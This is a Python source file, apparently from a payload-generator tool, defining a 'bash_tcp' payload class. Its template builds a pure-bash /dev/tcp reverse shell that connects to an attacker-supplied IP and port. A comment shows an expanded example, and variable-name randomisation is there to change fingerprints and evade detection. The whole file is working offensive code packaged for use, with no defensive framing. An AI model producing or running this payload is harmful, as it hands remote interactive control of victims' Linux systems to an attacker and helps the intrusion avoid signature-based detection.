"""Bash /dev/tcp reverse shell.

Works on most modern bash builds (compiled with --enable-net-redirections,
which is the default on every mainstream distro). No external binaries
required - useful when nc / python / socat are unavailable.

Variable randomization is applied via the {{VAR_SH}} placeholder so
re-running produces different fingerprints even WITHOUT --obfuscate.
"""

from payloads.base import Payload


class BashTCP(Payload):
    name = "bash_tcp"
    os = "linux"
    category = "terminal"
    description = "Pure-bash /dev/tcp reverse shell. No external binaries."
    language = "bash"

    vars = ["VAR_SH"]

    # The template lives inside `bash -c '...'` so the inner $VAR_SH
    # expansion happens in the spawned bash, not the calling shell.
    # After substitution this becomes (e.g.):
    #   bash -c 'aBcD12=/bin/bash; exec 3<>/dev/tcp/IP/PORT; $aBcD12 -i <&3 >&3 2>&3'
    template = (
        "bash -c '{{VAR_SH}}=/bin/bash; "
        "exec 3<>/dev/tcp/{{LIP}}/{{LPORT}}; "
        "${{VAR_SH}} -i <&3 >&3 2>&3'"
    )
